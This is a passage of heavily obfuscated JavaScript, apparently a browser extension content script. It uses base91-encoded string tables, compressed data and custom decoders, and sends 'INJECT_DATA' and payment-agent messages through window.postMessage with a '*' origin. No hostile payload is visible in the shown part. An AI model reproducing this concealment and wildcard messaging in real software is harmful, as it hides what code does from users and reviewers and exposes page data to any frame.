3270\u0B67\u0A3D\u086A\u0238\u3A41\u3529d\u46B8\u3301\u0127\xC5\u24E4\u3B42\u1231\u78FA\u2762\u3962\u5CA7#\u0480\u2971\u4054\u209C\u2800\u0C23\u7421\u30B9\u4578\u3022\u0860\u503E\u04B0\u0542\u0968\u404C\u4120\u3EA0\u4834\u6024\u0780\u0F60\u1A2B\u28FE\u77C2\u3D22\u2426\u70A8\u0760\u2CB1\u0720\u2891\u4784\u2662\u0427\u24EE\u7580\u2DA6\u4C38\u2045\u7460\u36A9\u083E\u4028\u4F30\u30A3\u3362P\xA1\u28A0\u6022"\u4190\u25E2\u4C31E\u09F4\u6220\u742C\u1A14\u0250\u25C7\u172B\u28BC\u0762\u3A22\u502C\u282B\u0800\u35A1\u492A\u331C\xA0\u3F2A\u5824\u40E0\u03AC\u18C1\u4528\u3908\u2338\u0AA1\u0724\u1AB7\u0412\u3B30\u083D\u0840\u023C\u06E2\u302C\u40FC\x8D\u0361\u7434\u2A91\u10A0\u3DD34\u10B7\u0710\u2DA0\u703D\u4023\u036A\u28A2\u2822\u109F\u021D\u24DA\u1F3A\u205A\u0530\u2723\u2437\u302D\u5338\u18E3\u7821\u30B9\x88\u02E3.\u591C\u1628\u2660\u7432\u2102\u05D0\u2AE6\u442C\u30E5\u0500\u2F21\u7276\u6045\u21A0\u386A\u0EA4\u4041\u31E3\u1122\u20B2\u2681\u2480\u0E23\u50BA\u2063\u4700\u1D66\u0EB3\u40E8\u0583\u3F22\u5BA3\u20DC\u07C2\u2F22\u3331\u4102\u074E\u1040\u3C3D\u7063\u44C8\u2402\u1038\u2050\u010C\u4C22\u7B6D\u20F3\u016C\u46A3\u7834\u713A\u0418\u2723\u5128\u08A8\u0508\u3B43\u4C28\u3080\u054B\u1122\u4C37\u30CA\u14E8\u2DA3\u3C39\u29CF\u04C0\u3A32\u0EB7\u30C0\u1338\u2EE3\u0840\u30D1\u49F0\u2387\u1B43\u3073\u4500\u1040\u222D\u1A0F\u1585\u3523\u5E27%\u03C8\u0162\u5827\u2056\u0460\u0E23\u103B\u60CC\u0600\u3FCB\u57A7\u20FC\u0750\u2642\u5DFF\u4070\u0598\u0920\u50C0\u4023\u0580\u21F0\u2032\u70DD\u16B0\u0DE0\u1A22\xFC\xF8\u221B\u2C33\u18A3\u4810\u36E5\u5B2B\u291E\u058C\u6661\u4937\u644E\u041D\u0B48\u406Af\u2460\u2637\u2428\u4106\u0764\u3B20\u0E2D\u50E1\u0120\u2320\u6E28\u38E8\u0524\u39A3\u3821\u3100\u53AC\u1245\u6336\u608A\u0340\u2403\u582C\u0160\u41A0\u2221\u1A5D#\u07F4\u3886\u103C\u211E\u0110\u0EA3\u042E\u58CA\u10EA\u5F53\u7429\u20D6\u0798\u34A3\u0A25\u20FD\u13C8\u2A23\u5828\u483A\u0338\u2840\u25FA\u410C\u0760\u0EA1\u462E\u58B1\u4E28\u3061\u3775\u4108\u0250\u7FA2\u69A7\u2914\u2201\u029A\u2E35\u405A\u5048\u29A3\u50A3\u2071\u4838\u3EA3\u7BE8\u4883\u04C0\u1EF4\u0620\u30D4\u0344\u18E1\u5A2F\u70A8\u0524\u04E7\u7834\u10E1\xD2\u0AA2\u17AD\u20DB\u010B\u1BA2\u5031\u3CF3\u0208\u2523\u503D\u408AR\u2CC5\u013D\u40C8\u06B0\u0360\u25E5\u2095\u03AC\u3FA3\u442A@\u049C\u1D81\u4037\u409A\u2BCC\u30A0\u0827\u50DB\u0760\u28A1\u013F\u4070\u31D8\u31CB\u79B6\u60E6\u2DF8\u18C2\u422E\u18E5\u2D78\u4F62\u582B\u28B8\u0754\u7D20\u1E75\u4458\u0500\u2223\u2C2D\u211A\u03C6\u18E3\u2C3F\u144E\u06FE\u3061\u0135\u4030\u03AC\u5A46\u4358\xA9\u0120 \u08A5\u0320\u1097\u5DCB\u4B30\u0260\u1227\u0842\u2181\u21C0\u258B\u1175\u4153H\u44A6G\u2176\u4A91\u1025\u3052\u013E\u1530\u02EA\u2830\u5128\u12E4\u0161\u0F47\u2213\u0120\u53AC\u60A8%\u02FC\u44A1\u0DCC\u23A0\u0730\u078C\u2054\u6095\u5720\u046F\u619B\u5B30\u0520\u558E\u2021\u220D\u5050\u0D23\u4020\u51A3\u5A3D\u02A0\u05C2\u21E3\u5920\u6F92\u479F\u0540\u078D\u6509\u0760\u0CEC\u21C0\u5F8C\u245F\u5B30\u0146\u2820M\u16E0\u4020 ',
      decompressedData,
      decompressedDataOutcome;
    decompressedData = moduleFacade.decompressFromUTF16(compressedData);
    decompressedDataOutcome = decompressedData.split("|");
    computedNumber = function (callArgument) {
      return decompressedDataOutcome[callArgument];
    };
  }
)();
/*
 * SUMMARY: Decodes base91 encoded text into bytes.
 */
function internalHelper(_encodedText) {
  var base91Alphabet = 'R80*:43db!.wlC?Y(V9#hA_WI`aZq5DEx/egnSz}OGNBT$tLv>]"fyJ=MmU[<c|iu%HjoFps6,X~@KP^2k1{+;7rQ)&',
    encodedText,
    encodedLength,
    outputBytes,
    bitAcc,
    bitCount,
    lastValue,
    charIndex;
  encodedText = "" + (_encodedText || "");
  encodedLength = encodedText.length;
  outputBytes = [];
  bitAcc = 0;
  bitCount = 0;
  lastValue = -1;
  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
    var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
    if (indexofMap === -1) continue;
    if (lastValue < 0) {
      lastValue = indexofMap;
    } else {
      /* 14 => bit length for large values */
      /* 13 => bit length for small values */
      /* 88 => threshold for bit length choice */
      /* 8191 => bitmask for value comparison */
      /* 91 => multiplier for delta encoding */
      lastValue += indexofMap * 91;
      bitAcc |= lastValue << bitCount;
      /* 14 => base91 bits added per long encoding step */
      /* 13 => base91 bits added per short encoding step */
      /* 88 => base91 alphabet length guard */
      /* 8191 => base91 decoder bit-window threshold (13*629+14 boundary) */
      bitCount += (lastValue & 8191) > 88 ? 13 : 14;
      /* 7 => minimum bits remaining to flush */
      do {
        /* 255 => mask to get lowest byte */
        outputBytes.push(bitAcc & 255);
        bitAcc >>= 8;
        bitCount -= 8;
      } while (bitCount > 7);
      lastValue = -1;
    }
  }
  if (lastValue > -1) {
    outputBytes.push((bitAcc | (lastValue << bitCount)) & 255);
  }
  return i4mzzn9(outputBytes);
}
/*
 * SUMMARY: Retrieves a decoded string from cache or decodes it using base91 if not cached.
 */
function getDecodedString(decodeFn) {
  if (typeof stringCache[decodeFn] === "undefined") {
    return (stringCache[decodeFn] = internalHelper(charCode[decodeFn]));
  }
  return stringCache[decodeFn];
}
// ── init block: data: "m!Bxm<nnOh_.uYyZQVZxa@~5", "kp=qi=uIT?Q`ZaqgnmXx7fS~" ──
stringCache = {};
charCode = [
  "m!Bxm<nnOh_.uYyZQVZxa@~5LA?=[pIqxBaxOgHXouAFY*?",
  "kp=qi=uIT?Q`ZaqgnmXx7fS~_uv|Q*)N95Jq`",
  "H*(/on)8",
  ".iXy3vUU:",
  "q%oa#{=Wl[ffu[re_8",
  "!mlE<UHIdCQkfY?aJl(/<}4CIV#^?c~zAmP,%kDlyJSf<Z]OA%D=q",
  "@hF]&mFdFuheS()Ny$d!F^LCv9wC8",
  'U%Ux<^s"3.rj.khObWD@3X^^QhN|~azz`or!',
  '9<9KOJTl2!u,~Z2}2SF]ZgCLLy+b:{4#Ym%"&@R',
  'eoTEUePU"<IhWz;gy$D!I{XthJLH0cUnKw*',
  'gl|=1nB;{m/^+s&n8Y+Kx["5PYl.l*VhOXzfxP23;U%,#Z5n4>$XKv6I3',
  "4op,(fRIHmU>WazI}aJEqg?I_#{5Z]*9",
  "n<O!]M}gn#YSK:ESL|05O~AGLb3J=zeD/mE3",
  ':W.x?FVgEHV^zpnzc[3/y}(nPy",R',
  "Q%4=Ng4C(A:1xLheH$%xv+Tl%lJHxL6#M|td",
  "OVN63nWk%!Ofhs$ZKod!",
  ",o>Z(=`#CAzELUDnXW~5eJkg,|8J/6tO=3SEnMoDyJ|9RZPO!5AEa",
  "U$+seg^CvYPb2[MeZYv3Xk<XQhdo~*wh",
  "`O{b_Ovtd",
  "ES=:>pC`^Y&ktc,`WXc=f};;Ihi?0k9q<eT.};UU1!vqbYl",
  '0>a~,<_fx!DF6IOS9a"bKFqfT%{K}a7ZLBz:7FR',
  "O5RDV@m5hmTqf*3SmV|d",
  "wmcE1m<DZ?Kx[17G(!exG,M9#l=@R",
  "D%I!Hv}8",
  "+[cX>KGC>9zHB0",
  "JoR~4k6tkJ:!J`sIb8",
  'A"Hb}L+loJlS8',
  "%Vd!;{Xf;CE|@YZqKeZ6eJz2<b9v8",
  "Xwcd7$C`Hl?Z~p<NdmGZ=tR9/93^c:#OsE*",
  "3s~]l]qlqA",
  'eX"yr]17;#152Z@`P[{x%kEka?=H;2}SQv;dB,k"iiTFk2(Zu*pqn[x0',
  'ItoXtiZFdCGdz`AGj"]b)@5gF#^i]`Ug4<}:IfXUVl',
  "SoO>!^>GT|>@gp!",
  'SsJf"1`dxY?ebY(}DB;]q;7e,Uq=Y]SS*xv3b=8GBM.W<*)q:g?=h',
  'So=,zJ+Uou1X~zvOwsq=1FNlN?`"N`0I(8',
  "+[/xxLG8,UY^^p}9Sh@K3|af:uw~|CbS=?Ks_m238!QX@I.a9Y*",
  "LeEq};>iX?_eIZYZgoyf&{$i?Hv2k6*90xaZ>S.DoJSdB1mW^?h.",
  '+`=:z;mLlV+_xs[N"mN~:^M0yJ_"MZxVJ?N67mnU!.',
  'CYgxD;O99!z*"pHDPpE,%nr8',
  "h<{ao<i8AUe@dY6zHO0",
  "oJ5:Vn3De!w6<Y`g5%N5a",
  '&he"t1^d8li[}a[N"e*',
  "bio.D;s5)|wosU^ZNV#5(]{5TwW=y(kOc!s!i^(u:u;5hsRnxtY!3]Gk:",
  "#<ld2=EL*",
  'gvmxt1X7D9Xyb{d`9s/3lvzI{#(~lv4BSv~y*|u28ieALU!}Q*"yk/`kX?',
  "jW:K:vLmdU/",
  "WsX4(z0b=uA.3k6zM[jKRvSm`%~Xv:",
  "X|bDFe6tp#D@pk<WQR",
  ":m4@*63UiiGvH>UG",
  "NX8Zh[ftOCN2+IuD9m&Kk{oo6h#^{[an",
  "F|;a.F@O&w1pInY}||i@itzlI%B",
  "EJFfN>N2g!1w8",
  '#"k"f1TItA5.8',
  ']mM"zSeD:JY6dz8I',
  "t!k3&,&f:!A1pkJO3g?ES;vOV9(6uY}#d9;a<KL8Ghw~hL0n#t0",
  'a<;qtMY`N[r#*1F#RBT5`{PflAT2GveDz"axfiLL[%M>acRN"3=qJiB8',
  "o$<E;{bbj<m2oY{q9SlX#ze75[hS~z6zYs|EJyzfDiD=g0{qF$)b",
  "!ogX$2mWulPMtSOaAJ~]2fWGo!",
  ')h6>2m)gmULAKn~#"S5E9|&f@%C6#ZAqm"2!',
  'd>=@""w~}C0e+g`5zh06KXTO!%iA*zbEVa(/|+LmbUEV({{Z3a{4TpV`Y9',
  "49xJ86M9|9",
  "R<_!;svuP9dJls)5k3r,xP*`2lA3[p3I(J&4f}iLhu9|#?5n~R",
  '7%},x2$LY<NAr?8S>Js>k|iitbw~"?)G#Y?Ev>P9xi>',
  ":9C.A@wGc9p9M{)q,Wc=Ws_IB|Z65:d`wlM3d^92#mE@WzsSmW5XRnL8",
  "H,^:b=R",
  "(9VDNMkCTwFxYzH95%LJlvHtZ[kx*1EWD%yq6nk8lA],1a/I{p|:1@jWyC",
  '%"xJA@Qt*m%Khs*Sm%*',
  'Vm=JQP^"1l3%vZ=qJmzf&$7lBM)_=?3',
  "n3sqBJJfgJSF@6ZNo!=@Fex9ul|>{a2Z2eaZEf~8",
  'd5]x6|$g2!PKOsRNB"EDfSN20<B2b(,zwii!SM"LR<hIX`7Gwmpq6eR',
  'k$I"1]ot+m#C34',
  '0B3=},"WPM1XN`pIAxAd',
  '"la"fKplrh6Kv*3B89W,)[|Dn#6,~{<no,>Z%6Ql1lE^2Z;g8ildnO.tmh>',
  'mo~K6|PeU?;bzc3S4J]ZXXFd"udJ$vTa>R',
  "k%:5?k(nd",
  "JOh5$gK8;Um",
  "A3&x0v;5*!EVxLU5wo+K*6jg5?VF.a.",
  '3xL>.kb90mpxak^}Svf5JK2ltis2[zHVG"|!g;=8|[.D:YyOvOs!~X,mwV/',
  'mVAd.z%8n!S66YFESljy"ttfklowPF;Ge"f.<"!k$wjMOL5WOs^,87R',
  't"|ECn/#4#iA:YB#%!E:snwG^l',
  "/*ID_s+f2Y:1({jDio<=v+;CFJa6R",
  "Oosqse.t[%uiGvWg73`PY=IIxm}",
  "bm/6>+n9^MhELz~}r|8ZK{Sd!V[[JC49Ma8JSM:DYY",
  'noWJG2*G|baI@Y)q;pi3>"9X@b;X5cfe::0',
  '?tq.T1Bdi91b%nHI~V=>myyd6CKXf*ZVK"IPp^4`X?/h9kC',
  "5ly.&[&e`V?.iz)gGBJ@>p6U>9L[!vunltmbW@MomVy",
  '[a$d(zul8!]I8(097pP,Z{"g592w>:TzP|kb3FbIBw]wsUzzoW[5d|N0',
  "*m^3Z{DX<bhU!<X`^qUbr/n9`%<f/vmqf%@d9ncGa?VFl+/Sn<aZA",
  "K%hK075d9l8(^z.`E<@d,^gm<b",
  'O5."utsmKw9SS(dz;R',
  '?9[xReD0dUKtV6RNr$cXyyl9$Al~k<WG:</"fM0pMU=',
  ";q@K!nQe_CQXUc(ha5+5A",
  "gmcfRUnl.hup2*WquET5`fAdPb;5I{%V}5I!2|PO*Jhv2*",
  "05VZ%+cgTVPK8",
  "{}w5J1Eipu#Z(L?aoW6>&{.D0!hFt0`glWhK7/0D1l(|m<%IK`CE@{b7:",
  'AondH6WL*<UHX`RB?iO!c6tt]YtI<YNzq5Sd0n]tYi"2q{b#]lGDC',
  "`<+a*|yd{uuM`:s`EJEql@/myu,jY?eSnXRD5[?0",
  "YYtE[Kh0.%wora7OD8",
  "WYhKPka0",
  ".:*xxsR",
  "(Bq1u}a]CqSRe{C",
  "}BC.BJ!#q%g=G:",
  "pu5Nn",
  "+m2.?)!I0,c?[0",
  "#2UNs",
  "]BUx`k.]#",
  "]`UxA_x7!:I^2&",
  "^tIuQ",
  "dOKk1R#c^$#89;X>dOE#&H]M05|]B,",
  "A9(S9_x7!:I^2&",
  "lfcn8@qM#",
  "h,u]H.8M*FCS4*$vD4_!*^6]&",
  "~9P)mlxLTJ4!f`~Q(fKkK/Bkm(saw",
  "<mv2hs|(;xacD)Q91WLM",
  "zWtKB4GvZ",
  "9)tCJspn",
  "oZDXL",
  "CvBX7",
  "~8IX6|Ln",
  "jjPrWFMLd",
  "jj}WtvTLoz%G/j",
  "RZ%r7",
  '55Dy1EmtF0"Ilj',
  '|gTE.0d<CMdp)R:"|gfdjDtL!?bt;Z',
  "|gTEx.Uz3z",
  "t;k^5E~td",
  "t5k^[G^,QiBClj",
  "O5$|fsB1;A",
  ");n$AT`)M",
  "%eR&l`?Rm,Y",
  "|Qu&t",
  "dC!uC4GTB|)w#H",
  "wE)eL",
  "I.V&i0h&:Re",
  "k.7uL",
  "b+EA+aHjUzs:LJ",
  ":7srI",
  "n+,g~:@Vy&~M1RIV",
  "mZ#>bDVYfz7rO{+Qhgbd",
  "~{tM9V*~y",
  "~9tMJFM1j.uT&O",
  "Tzu>h",
  "}Ps^c5!x@_hXY,lj[:cy",
  "ZP)Xh",
  "@ZXtD~pLaP_Yi(XLWGn",
  "@ZXtD~pLaP_Yi(XLWGxyR&)>j",
  "Ego%mI|YsP9#L6y",
  "W_D;K.2WS",
  "WKD;@T;(ZM[V~^",
  "Ve[H?",
  ".`q]|P0Q:%U+gOa",
  "!9Wp?",
  '|gTEHG"L}z',
  "bj1r|~s1G,8",
  "[)1r)G^,QiBClj",
  'E6"<$~pLaP.#L6y',
  'B"iCA',
  "EFK3Q|G(a",
  "()t]7",
  'E=t;=+rv7".>c`',
  ">1.p^",
  "4d5sfqJ3!nH%3dD",
  ":=0R^",
  "UCWO.",
  "*1^GciY2~9+321Z",
  "pT?F.",
  "o1/*=vs2H",
  "|gTE8M^1/z)>@=%7!^wdaC`3",
  "~8`G~$(td",
  'B)"]pqb',
  "O5#r",
  "~8IX%h)15@)*~o#e",
  "?)Yl/u+E<K+p?8C7",
  "WeCg]@/fD",
  "U+Es+Q5wM69%Ig",
  "%&9l{",
  "r)a0ZJ8~FJ;+p]1k!Y9Ot?1f*E^3gD",
  "k+g,+>d",
  '"SC`T<]1b;r1k67Y?wc<PV]1fz[',
  "g;6X6|^,QiKasj",
  "DAi*]s%Du",
  "D]i*|y*_(OUN}>",
  "NCUIR",
  ")BN2TrPXfA.XihR<;{tr,=PXkl|",
  "xAhIhn*_(O@z4>",
  "jGQI$",
  "BGC`t6;E?6tZDa^",
  "(=k^",
  'eu_(c*()|wh"lr',
  '"zhQg',
  "p=6ReiKR[iet3N(",
  "1._(",
  "Ft3Q?",
  "=KiQiA()|w!Nqr",
  "BGC`>~7B!0]A)RtSAen",
  "|gTEw&xL+1j1W~cWEg,YaUb",
  "1;$|ZKNs%,2<3}U9",
  "a_u600`7DH`D_NZ~,MO+n`q",
  "x.5}",
  "4FY+K0ne.",
  "u{N:8<@P3s[YWKbWP)1qF[~q&}",
  "DDA]E4]uMn",
  "#EFIp8H",
  "[Dk~L#R8r]iL8j_5AvmhOStsZ=V<7q`53!j~m75AAUoLGLsVppETUw`J1",
  "=i5}ib%XS>~oAr",
  "oK~+T",
  "c;/,dtIh(&5.E8:CU9Y7j&M[D&zuP",
  "FFO+n`q",
  "vt~TW7BvZ",
  "Ayw<C}CaFn)",
  "<m:aL7R1^F5/bL",
  "Af9_1",
  "OPajeNB8q$4e5q",
  "+a)sh",
  "%$(Xk>%q",
  "xER?Z3@Mm",
  "zMfJ`",
  "ibqh/+@mF^#nV$`m2/5]",
  "k6&968X.1@fzTi",
  "3dBPzI3N",
  "p%UF=M5.]",
  'Nl*g8wqkHJi}!@"oD29Py@BFDM(',
  "##/haBS",
  "%=,>WG{[",
  "RNaYFC(7o",
  '1P*R&"DYo',
  '"ZLCWr03U@&|96S93kVdi&KdGt',
  "PPZRD^K",
  '221A{#A"Ha',
  "X&GDv!a",
  "SzYB@X:!*]T@!q49PH}6%pfn1MdL/bM=Oz&B[TAX<$tflN89_&0{6TiH",
  "|ji<j>VdA.E?:y",
  "za>x$",
  "@`R=%0_7[ys|W)2M1pZ.*ywHfy5tN",
  "QQPxG<~",
  ")X*,zD)A",
  "3li#TaeFt",
]; // ── function: data: "return this" ──
/*
 * SUMMARY: Returns the global object window or global.
 */
function callbackFn() {
  var globalGetters = [
      function () {
        return globalThis;
      },
      function () {
        return global;
      },
      function () {
        return window;
      },
      function () {
        return new Function("return this")();
      },
    ],
    getterIndex,
    emptyList,
    globalResult;
  getterIndex = void 0x0;
  emptyList = [];
  try {
    getterIndex = Object;
    emptyList.push("".__proto__.constructor.name);
  } catch (caughtError) {}
  controlFlowLabel: for (globalResult = 0; globalResult < globalGetters.length; globalResult++)
    try {
      var globalContext;
      getterIndex = globalGetters[globalResult]();
      for (globalContext = 0; globalContext < emptyList.length; globalContext++)
        if (typeof getterIndex[emptyList[globalContext]] === "undefined") continue controlFlowLabel;
      return getterIndex;
    } catch (caughtError) {}
  return getterIndex || this;
}
localState = callbackFn() || {};
_charCode = localState.TextDecoder;
__charCode = localState.Uint8Array;
secife = localState.Buffer;
___charCode = localState.String || String;
yIhS_Sz = localState.Array || Array;
moduleFacadeAlt =
  /*
   * SUMMARY: Runs a block of module logic. Returns computed values.
   */
  (function () {
    /* 128 => size of output character buffer */
    var yihsSz = new yIhS_Sz(128),
      callbackFnAlt,
      emptyList;
    callbackFnAlt = ___charCode.fromCodePoint || ___charCode.fromCharCode;
    emptyList = [];
    return (
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (items). Returns a result.
       */
      function (items) {
        var decodedChar, currentByte, itemCount, loopIndex;
        currentByte = void 0x0;
        itemCount = items.length;
        emptyList.length = 0;
        for (loopIndex = 0; loopIndex < itemCount;) {
          /* 18 => compression dictionary size */
          /* 239 => three-byte UTF-8 upper limit */
          /* 31 => control character upper limit */
          /* 223 => two-byte UTF-8 upper limit */
          /* 127 => ASCII character upper limit */
          /* 12 => ASCII character upper limit */
          /* 63 => ASCII character upper limit */
          currentByte = items[loopIndex++];
          /* 18 => numeric constant used in the surrounding arithmetic (currentByte <= 127 ? decodedChar = currentByte : currentByte <= 223 ? decodedChar = (curre) */
          /* 239 => numeric constant used in the surrounding arithmetic (currentByte <= 127 ? decodedChar = currentByte : currentByte <= 223 ? decodedChar = (curre) */
          /* 31 => numeric constant used in the surrounding arithmetic (currentByte <= 127 ? decodedChar = currentByte : currentByte <= 223 ? decodedChar = (curre) */
          /* 223 => numeric constant used in the surrounding arithmetic (currentByte <= 127 ? decodedChar = currentByte : currentByte <= 223 ? decodedChar = (curre) */
          /* 127 => 7-bit ASCII / sign mask */
          /* 12 => bits per base91 digit pair (avg) */
          /* 63 => numeric constant used in the surrounding arithmetic (currentByte <= 127 ? decodedChar = currentByte : currentByte <= 223 ? decodedChar = (curre) */
          currentByte <= 127
            ? (decodedChar = currentByte)
            : currentByte <= 223
              ? (decodedChar = ((currentByte & 31) << 6) | (items[loopIndex++] & 63))
              : currentByte <= 0xef
                ? (decodedChar =
                    ((currentByte & 15) << 12) | ((items[loopIndex++] & 63) << 6) | (items[loopIndex++] & 63))
                : ___charCode.fromCodePoint
                  ? (decodedChar =
                      ((currentByte & 7) << 18) |
                      ((items[loopIndex++] & 63) << 12) |
                      ((items[loopIndex++] & 63) << 6) |
                      (items[loopIndex++] & 63))
                  : ((decodedChar = 63), (loopIndex += 3));
          emptyList.push(yihsSz[decodedChar] || (yihsSz[decodedChar] = callbackFnAlt(decodedChar)));
        }
        return emptyList.join("");
      }
    );
  })(); // ── function: data: "utf-8" ──
/*
 * SUMMARY: Decodes encoded data using available decoding methods.
 */
function i4mzzn9(encodedData) {
  return typeof _charCode !== "undefined" && _charCode
    ? new _charCode().decode(new __charCode(encodedData))
    : typeof secife !== "undefined" && secife
      ? secife.from(encodedData).toString("utf-8")
      : moduleFacadeAlt(encodedData);
}
function helper() {}
// ── function: data: "value", "configurable" ──
/*
 * SUMMARY: Decodes base91 encoded text and converts to string.
 */
function internalHelperAlt(callArgument, maxLength = 1) {
  /*
   * SUMMARY: Decodes base91 encoded text into bytes.
   */
  function internalHelperNext(callArgumentAlt) {
    var base91Alphabet = '2EegntZQO6^uCkvKPFj8>H,*c;(/wm]USp"=a40hMzdBYs|$R59xWX1~7[G@+{T?bqyi_)3!:N}f`ArJ.lI%DV&#<Lo',
      encodedText,
      encodedLength,
      outputBytes,
      valueBuffer,
      bitBuffer,
      lastValue,
      charIndex;
    encodedText = "" + (callArgumentAlt || "");
    encodedLength = encodedText.length;
    outputBytes = [];
    valueBuffer = 0;
    bitBuffer = 0;
    lastValue = -1;
    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
      var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
      if (charToValue === -1) continue;
      if (lastValue < 0) {
        lastValue = charToValue;
      } else {
        lastValue += charToValue * 91;
        valueBuffer |= lastValue << bitBuffer;
        bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
        do {
          outputBytes.push(valueBuffer & 255);
          valueBuffer >>= 8;
          bitBuffer -= 8;
        } while (bitBuffer > 7);
        lastValue = -1;
      }
    }
    if (lastValue > -1) {
      outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
    }
    return i4mzzn9(outputBytes);
  }
  /*
   * SUMMARY: Decodes a cached encoded key if not already decoded.
   */
  function getDecodedString(encodedKey) {
    if (typeof stringCache[encodedKey] === "undefined") {
      return (stringCache[encodedKey] = internalHelperNext(charCode[encodedKey]));
    }
    return stringCache[encodedKey];
  }
  Object.defineProperty(callArgument, "length", {
    ["value"]: maxLength,
    ["configurable"]: false,
  });
  return callArgument;
}
// ── init block: chrome.runtime.sendMessage, chrome.runtime, chrome.runtime.lastError | listens: message ──
(
  /*
   * SUMMARY: Registers event listeners, then sends messages to the extension runtime and handles incoming runtime messages and reads and writes extension storage. Returns computed values.
   */
  function () {
    /*
     * SUMMARY: Decodes base91 encoded text into bytes.
     */
    function internalHelperNext(callArgument) {
      var base91Alphabet =
          'H#bRELZDaTMpmqCWhFV8x@=!z1`.w<v2_dJ9G$0PyI;r{u+,B%)[/U]A6"c5tQ*n~>Ne4iof&?7:^KOl(}jsSYk3gX|',
        encodedText,
        encodedLength,
        outputBytes,
        valueBuffer,
        bitBuffer,
        lastValue,
        charIndex;
      encodedText = "" + (callArgument || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      valueBuffer = 0;
      bitBuffer = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
        if (charToValue === -1) continue;
        if (lastValue < 0) {
          lastValue = charToValue;
        } else {
          lastValue += charToValue * 91;
          valueBuffer |= lastValue << bitBuffer;
          bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(valueBuffer & 255);
            valueBuffer >>= 8;
            bitBuffer -= 8;
          } while (bitBuffer > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
      }
      return i4mzzn9(outputBytes);
    }
    /*
     * SUMMARY: Decodes a cached encoded key using a custom function.
     */
    function getDecodedString(encodedKey) {
      if (typeof stringCache[encodedKey] === "undefined") {
        return (stringCache[encodedKey] = internalHelperNext(charCode[encodedKey]));
      }
      return stringCache[encodedKey];
    }
    /*
     * SUMMARY: Decodes base91 encoded text with a custom alphabet.
     */
    function internalHelperVariant(callArgument, callback, arg_2_2) {
      if (!arg_2_2) {
        /*
         * SUMMARY: Retrieves a decoded string from cache or decodes it using a callback if not cached.
         */
        arg_2_2 = function (callArgumentAlt) {
          if (typeof stringCache[callArgumentAlt] === "undefined") {
            return (stringCache[callArgumentAlt] = callback(charCode[callArgumentAlt]));
          }
          return stringCache[callArgumentAlt];
        };
      }
      if (!callback) {
        /*
         * SUMMARY: Decodes base91 encoded text into bytes.
         */
        callback = function (callArgumentAlt) {
          var base91Alphabet =
              'j102;93xz|A7KL~$8+"/yl!rsnTH?.>BNVW5QX`Om:&<cM})wv^(bg{p*,@=aFeZ]GDU4_tuEYSqkCJ[hPR#i6Iofd%',
            encodedText,
            encodedLength,
            outputBytes,
            valueBuffer,
            bitBuffer,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentAlt || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          valueBuffer = 0;
          bitBuffer = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
            if (charToValue === -1) continue;
            if (lastValue < 0) {
              lastValue = charToValue;
            } else {
              lastValue += charToValue * 91;
              valueBuffer |= lastValue << bitBuffer;
              bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(valueBuffer & 255);
                valueBuffer >>= 8;
                bitBuffer -= 8;
              } while (bitBuffer > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
          }
          return i4mzzn9(outputBytes);
        };
      }
      window.postMessage(
        {
          ["type"]: "INJECT_DATA",
          ["data"]: callArgument,
        },
        "*",
      );
    }
    /*
     * SUMMARY: Decodes base91 encoded text into bytes.
     */
    async function internalHelperExtra() {
      try {
        /*
         * SUMMARY: Decodes base91 encoded text into bytes.
         */
        function internalHelperSecond(callArgument) {
          var base91Alphabet =
              '|w6,&~#a)xS5J(O`ToC78">gMQyN!v]Vu=PIW+3Af2e90ls1.{p4cn_^R/$[BFDhU:qHGr*tbzkL@dY%Ei;?KmZ}jX<',
            encodedText,
            encodedLength,
            outputBytes,
            valueBuffer,
            bitBuffer,
            lastValue,
            charIndex;
          encodedText = "" + (callArgument || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          valueBuffer = 0;
          bitBuffer = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
            if (charToValue === -1) continue;
            if (lastValue < 0) {
              lastValue = charToValue;
            } else {
              lastValue += charToValue * 91;
              valueBuffer |= lastValue << bitBuffer;
              bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(valueBuffer & 255);
                valueBuffer >>= 8;
                bitBuffer -= 8;
              } while (bitBuffer > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
          }
          return i4mzzn9(outputBytes);
        }
        /*
         * SUMMARY: Retrieves a decoded string from cache or decodes it if not cached.
         */
        function getDecodedString(encodedKey) {
          if (typeof stringCache[encodedKey] === "undefined") {
            return (stringCache[encodedKey] = internalHelperSecond(charCode[encodedKey]));
          }
          return stringCache[encodedKey];
        }
        const sendmessageMap = await chrome.runtime.sendMessage({
          ["type"]: "GET_PAYMENT_AGENT_STATUS",
        });
        window.postMessage(
          {
            ["type"]: sendmessageMap.enabled ? "PAYMENT_AGENT_REMOVE" : "NO_PAYMENT_AGENT_REMOVE",
          },
          "*",
        );
        return sendmessageMap.enabled;
      } catch (caughtError) {
        return false;
      }
    }
    window.addEventListener(
      "message",
      /*
       * SUMMARY: Sends messages to the extension runtime, then reads and writes extension storage and reads and writes web storage and posts cross-frame messages. Takes one argument (regexPattern). Returns computed values.
       */
      function (regexPattern) {
        /*
         * SUMMARY: Decodes base91 encoded text into bytes.
         */
        function messageListener(callArgument) {
